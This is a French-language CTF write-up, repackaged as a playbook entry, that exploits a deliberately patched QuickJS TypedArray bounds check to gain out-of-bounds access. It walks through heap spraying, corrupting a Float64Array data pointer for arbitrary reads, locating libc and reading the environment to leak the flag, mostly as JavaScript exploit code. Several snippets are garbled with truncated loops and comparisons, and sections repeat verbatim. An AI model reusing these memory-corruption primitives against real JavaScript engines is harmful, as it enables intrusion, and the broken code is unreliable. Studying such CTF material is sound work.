# PWN#006 — QuickJS TypedArray OOB Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C321509D8EBEE7DC`
> Repository: DazBot13-boopt/ctf-writeups
> Original path: pwn/pwn006-quickjs.md
> Source: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/pwn/pwn006-quickjs.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Unknown
**Difficulty:** 

## Description

Le service distant accepte du code JavaScript via stdin. Le protocole est le suivant : 1. Le wrapper (/challenge/run.sh) lit stdin jusqu'à une ligne contenant exactement ###RUN### (utilisé comme terminateur de heredoc). 2. La partie avant ###RUN### est écrite dans /tmp/script.XXXXXX.js (nom aléatoire via mktemp). 3. Le binaire qjs est invoqué : qjs /tmp/script.XXXXXX.js 4. La sortie stdout de qjs est renvoyée au client. Le binaire fourni est : qjs : QuickJS version 2024-01-13, PIE, stripped, dynamiquement lié libc.so.6 : GLIBC 2.42 (Debian) ld-linux-x86-64.so.2 et libm.so.6 : loaders et bibliothèques système

## Concept

Le service distant accepte du code JavaScript via stdin. Le protocole est le suivant : 1. Le wrapper (/challenge/run.sh) lit stdin jusqu'à une ligne contenant exactement ###RUN### (utilisé comme terminateur de heredoc). 2. La partie avant ###RUN### est écrite dans /tmp/script.XXXXXX.js (nom aléatoire via mktemp). 3. Le binaire qjs est invoqué : qjs /tmp/script.XXXXXX.js 4. La sortie stdout de qjs est renvoyée au client. Le binaire fourni est : qjs : QuickJS version 2024-01-13, PIE, stripped, dynamiquement lié libc.so.6 : GLIBC 2.42 (Debian) ld-linux-x86-64.so.2 et libm.so.6 : loaders et bibliothèques système

## Objective

Reproduce the documented solution for PWN#006 — QuickJS TypedArray OOB Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analyse du constructeur TypedArray
- Analyse du constructeur TypedArray (command 2)
- Vérification du bug
- Structure JSObject (64-bit)

## Tools

python

## Phases

### analysis: Analyse du constructeur TypedArray

Dans le source stock QuickJS 2024-01-13 (quickjs.c, ligne ~54682), le constructeur TypedArray effectue un bounds-check : En désassemblant le binaire patché, on trouve le code équivalent à l'adresse 0xa408e : Le patch remplace abuf->byte_length par abuf->byte_length + 0x1000 dans le test. Cela signifie qu'un TypedArray peut déborder de 4096 octets (0x1000) au-delà de la fin de son ArrayBuffer sous-jacent.

```c
if ((offset + (len  abuf->byte_length) {
    return JS_ThrowRangeError(ctx, "invalid length");
}
```

### analysis: Analyse du constructeur TypedArray (command 2)

Dans le source stock QuickJS 2024-01-13 (quickjs.c, ligne ~54682), le constructeur TypedArray effectue un bounds-check : En désassemblant le binaire patché, on trouve le code équivalent à l'adresse 0xa408e : Le patch remplace abuf->byte_length par abuf->byte_length + 0x1000 dans le test. Cela signifie qu'un TypedArray peut déborder de 4096 octets (0x1000) au-delà de la fin de son ArrayBuffer sous-jacent.

```asm
a408b:  mov  0x0(%rbp), %edx          ; edx = abuf->byte_length
a408e:  add  $0x1000, %edx             ; edx = abuf->byte_length + 0x1000  ← BUG
a4094:  add  %r8, %rax                  ; rax = offset + (len = (offset + len*size) → OK
a40a3:  lea  rsi, [rip+0x31e22]        ; sinon → "invalid length"
```

### analysis: Vérification du bug

Le TypedArray ctrl peut lire et écrire 0x1000 octets au-delà de son ArrayBuffer. Ces octets contiennent whatever se trouve sur le tas après le buffer.

```javascript
let ab = new ArrayBuffer(0x48);              // 72 octets de buffer
let ctrl = new Uint8Array(ab, 0, 0x1048);     // 4168 éléments demandés
print(ctrl.length);                            // → 4168 (au lieu d'une RangeError)
print(ctrl[0x47]);                             // byte dans le buffer (légitime)
print(ctrl[0x48]);                             // premier byte OOB (illégitime mais autorisé)
print(ctrl[0x1047]);                           // dernier byte OOB (0x1000 plus loin)
```

### analysis: Structure JSObject (64-bit)

D'après le source QuickJS, la structure JSObject en 64-bit a le layout suivant : Pour un Float64Array (class_id = 31 = 0x1F) : obj+0x30 : pointeur vers la struct JSTypedArray (utilisée pour les bounds-checks) obj+0x38 : pointeur vers les données réelles (où les reads/writes vont) obj+0x40 : nombre d'éléments (count) Stratégie : si on trouve un Float64Array victim dans l'OOB et qu'on écrase son u.ptr (obj+0x38) avec une adresse cible, alors victim[0] lira 8 octets à cette adresse.

Documented artifact:
Offset  Taille  Champ
------  ------  ----------------------------------------------
0x00    4       ref_count
0x04    1       gc_obj_type (4 bits) | mark (4 bits)
0x05    1       flags (extensible, free_mark, is_exotic, ...)
0x06    2       class_id (uint16)
0x08    16      gc header link (list_head : next, prev)
0x18    8       shape (JSShape*)
0x20    8       prop (JSProperty*)
0x28    8       first_weak_ref
0x30    8       union u.u1 — pour TypedArray : u1.typed_array (JSTypedArray*)
0x38    8       union u.u  — pour TypedArray : u.ptr (pointeur de données)
0x40    4       union u.count (nombre d'éléments)

### analysis: Spray de victims

On spray 200 Float64Array avec des counts uniques pour identifier quel victim est dans la fenêtre :

```javascript
let V = [];
for (let i = 0; i < 200; i++) {
    V.push(new Float64Array(new ArrayBuffer(8 * (0x10 + i))));
    // count = 0x10 + i (unique), class_id = 0x1F
}
```

### recon: Scan de l'OOB pour trouver un victim

On scanne la fenêtre OOB en cherchant le pattern d'un JSObject Float64Array : Le filtre (dp >> 40n) & 0xFFn === 0x55n vérifie que le byte 5 du pointeur est 0x55, ce qui correspond aux adresses heap PIE (0x555555...).

```javascript
for (let o = 0x48; o = 216) continue;  // dans notre plage de spray
    let dp = read_u64(ctrl, o + 0x38);         // data pointer
    if ((dp >> 40n) & 0xFFn !== 0x55n) continue; // doit être un pointeur heap
    // Trouvé ! victim à l'offset o, index = count - 16
    F = o; I = count - 16; break;
}
```

### analysis: 4. Primitive de lecture arbitraire

Une fois le victim trouvé à l'offset F avec l'index I, on construit la fonction de lecture arbitraire : Fonctionnement : 1. write_u64(ctrl, F+0x38, addr) : écrit l'adresse cible dans le champ u.ptr du victim (via l'OOB de ctrl). 2. V[I][0] : QuickJS lit obj->u.array.u.ptr + 0 * 8 = l'adresse cible. Le résultat est un Float64. 3. b2i[0] : convertit le Float64 en BigInt (même buffer, vue différente). On récupère les 8 octets bruts. Note sur la NaN-boxing : Les adresses x86-64 user-space (0x0000–0x

```javascript
let f2b = new Float64Array(1);                    // pour la conversion
let b2i = new BigInt64Array(f2b.buffer);           // vue BigInt sur le même buffer

let R = (addr) => {
    write_u64(ctrl, F + 0x38, addr);              // écrase le data pointer du victim
    f2b[0] = V[I][0];                             // lit 8 octets à l'adresse cible (via Float64)
    return b2i[0];                                // retourne comme BigInt
};
```

### analysis: Trouver un pointeur libc dans l'OOB

La fenêtre OOB contient divers pointeurs heap (0x5555...) et potentiellement des pointeurs libc (0x7f...). On scanne pour trouver un pointeur libc : Le pointeur libc fuité a un page offset stable de 0xc20 (vérifié sur 5 runs). En comparant avec les symboles du libc fourni, on détermine que ce pointeur est à l'offset 0x75c20 dans libc.

```javascript
let lp = 0n;
for (let o = 0x48; o > 40n) & 0xFF) === 0x7f) {   // byte 5 = 0x7f → libc
        lp = v; break;
    }
}
```

### analysis: Calcul de la base libc

On scanne vers le bas depuis le pointeur fuité, page par page, en cherchant le magic ELF (0x464c457f = \x7fELF) : La base libc est page-alignée et vérifiée par le magic ELF. Stable sur 5 runs locaux.

```javascript
let base = 0n;
let s = lp & ~0xfffn;                            // aligne sur une page
for (let i = 0; i < 512 && !base; i++) {
    let v = R(s);
    if ((v & 0xFFFFFFFFn) === 0x464c457fn) {    // magic ELF
        base = s; break;
    }
    s -= 0x1000n;                                 // page précédente
}
```

### analysis: Offset de `environ`

Dans le libc fourni, le symbole environ est à l'offset 0x1eee28 (section .bss) : L'adresse environ contient un pointeur vers le tableau envp (tableau de pointeurs vers les chaînes d'environnement, terminé par NULL).

**Expected:** $ nm -D libc.so.6 | grep environ
00000000001eee28 B __environ@@GLIBC_2.2.5
00000000001eee28 V environ@@GLIBC_2.2.5

### analysis: Lecture du tableau envp

La valeur 0x47414c46 est "FLAG" en little-endian (F=0x46, L=0x4c, A=0x41, G=0x47).

```javascript
let envp = R(base + 0x1eee28n);                  // pointeur vers envp[]
let p = envp;
for (let i = 0; i > BigInt(k * 8)) & 0xFFn);
                if (c === 0) { j = 64; break; }
                s += String.fromCharCode(c);
            }
        }
        print(s);                                 // → FLAG=<REDACTED_FLAG>
        break;
    }
    p += 8n;                                      // entrée suivante
}
```

### analysis: Conversion Float64 → BigInt

Les pointeurs x86-64 sont lus via V[I][0] (Float64). La conversion en BigInt utilise un ArrayBuffer partagé entre Float64Array et BigInt64Array :

```javascript
let f = new Float64Array(1);
let b = new BigInt64Array(f.buffer);
f[0] = V[I][0];        // lit 8 octets comme Float64
let ptr = b[0];         // même 8 octets comme BigInt
```

## Source

- Repository: `DazBot13-boopt/ctf-writeups`
- Path: `pwn/pwn006-quickjs.md`
- Commit: `71fa81a37e3725bc3e52100f0353e77d5884b185`
- URL: https://github.com/DazBot13-boopt/ctf-writeups/blob/71fa81a37e3725bc3e52100f0353e77d5884b185/pwn/pwn006-quickjs.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
